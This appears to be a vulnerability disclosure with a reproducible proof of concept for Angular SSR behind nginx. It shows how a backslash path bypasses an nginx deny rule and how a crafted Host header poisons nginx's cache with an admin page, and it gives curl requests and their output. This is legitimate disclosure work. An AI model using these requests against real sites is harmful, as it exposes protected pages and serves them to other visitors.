# Angular SSR renders pages nginx denies when the path has a backslash

`GET /x\..\admin` gets past nginx's `location /admin { return 403; }`, and `@angular/ssr` renders `/admin`, prerendered pages included. With `CommonEngine` the path can go in `Host` too, and nginx's cache then serves the admin page to everyone who opens `/public`.

The app is `ng new --ssr` on `@angular/ssr` 22.3.1 and Node 24, with three routes: `/public`, `/admin` and `/admin/report`. Every route renders on the server (`RenderMode.Server` on `**`) except `/admin/report`, which is prerendered. `src/server.ts` is the one `ng new --ssr` generates. [nginx.conf](nginx.conf) sends port 8080 to it, and port 8081, with `proxy_cache`, to [commonengine/server.mjs](commonengine/server.mjs): the `render()` call the `server-builder` schematic generates, with `allowedHosts: ['site.test']`.

## Why

The Node adapter [builds the request URL](https://github.com/angular/angular-cli/blob/v22.3.1/packages/angular/ssr/node/src/request.ts#L179-L185) with `new URL()`, which reads `\` as `/` in `http:` URLs and then resolves `..`. nginx treats `\` as a separator [only on Windows](https://github.com/nginx/nginx/blob/release-1.31.11/src/http/ngx_http_parse.c#L556-L557), so `location /admin` doesn't match. `CommonEngine` gets the URL [as one string](https://github.com/angular/angular-cli/blob/v22.3.1/packages/schematics/angular/ssr/files/server-builder/server.ts.template#L39) and [checks only its hostname](https://github.com/angular/angular-cli/blob/v22.3.1/packages/angular/ssr/node/src/common-engine/common-engine.ts#L98-L101), so with `Host: site.test\admin?` it renders `/admin`.

Same impact as [GHSA-6f35-j6gv-mcmq](https://github.com/angular/angular-cli/security/advisories/GHSA-6f35-j6gv-mcmq), through the path instead of a proxy header. 22.3.1 has that fix.

## Manual test

```sh
npm ci
npx ng build
node dist/app/server/server.mjs &
node commonengine/server.mjs &
mkdir -p tmp && nginx -p "$PWD" -c nginx.conf
```

```sh
curl -s -o /dev/null -w '%{http_code}\n' http://localhost:8080/admin
curl -s -o /dev/null -w '%{http_code}\n' --path-as-is http://localhost:8080/x/../admin
curl -s 'http://localhost:8080/x\..\admin' | grep -o '<h1.*</h1>'
curl -s 'http://localhost:8080/x\..\admin\report' | grep -o '<h1.*</h1>'
```

```text
403
403
<h1 id="page">ADMIN-SECRET-PAGE (server-rendered)</h1>
<h1 id="page">ADMIN-REPORT (prerendered)</h1>
```

`CommonEngine` behind nginx's cache: `/public` without nginx, then one request with the path in `Host`, then a visitor.

```sh
curl -s -H 'Host: site.test' http://localhost:4600/public | grep -o '<h1.*</h1>'
curl -s -H 'Host: site.test\admin?' http://localhost:8081/public | grep -o '<h1.*</h1>'
curl -s -H 'Host: site.test' http://localhost:8081/public | grep -o '<h1.*</h1>'
```

```text
<h1 id="page">PUBLIC-PAGE</h1>
<h1 id="page">ADMIN-SECRET-PAGE (server-rendered)</h1>
<h1 id="page">ADMIN-SECRET-PAGE (server-rendered)</h1>
```

curl sends the backslash as it is. Browsers turn it into `/`, so they can't be used here. To stop: `nginx -p "$PWD" -c nginx.conf -s quit` and `kill %1 %2`.
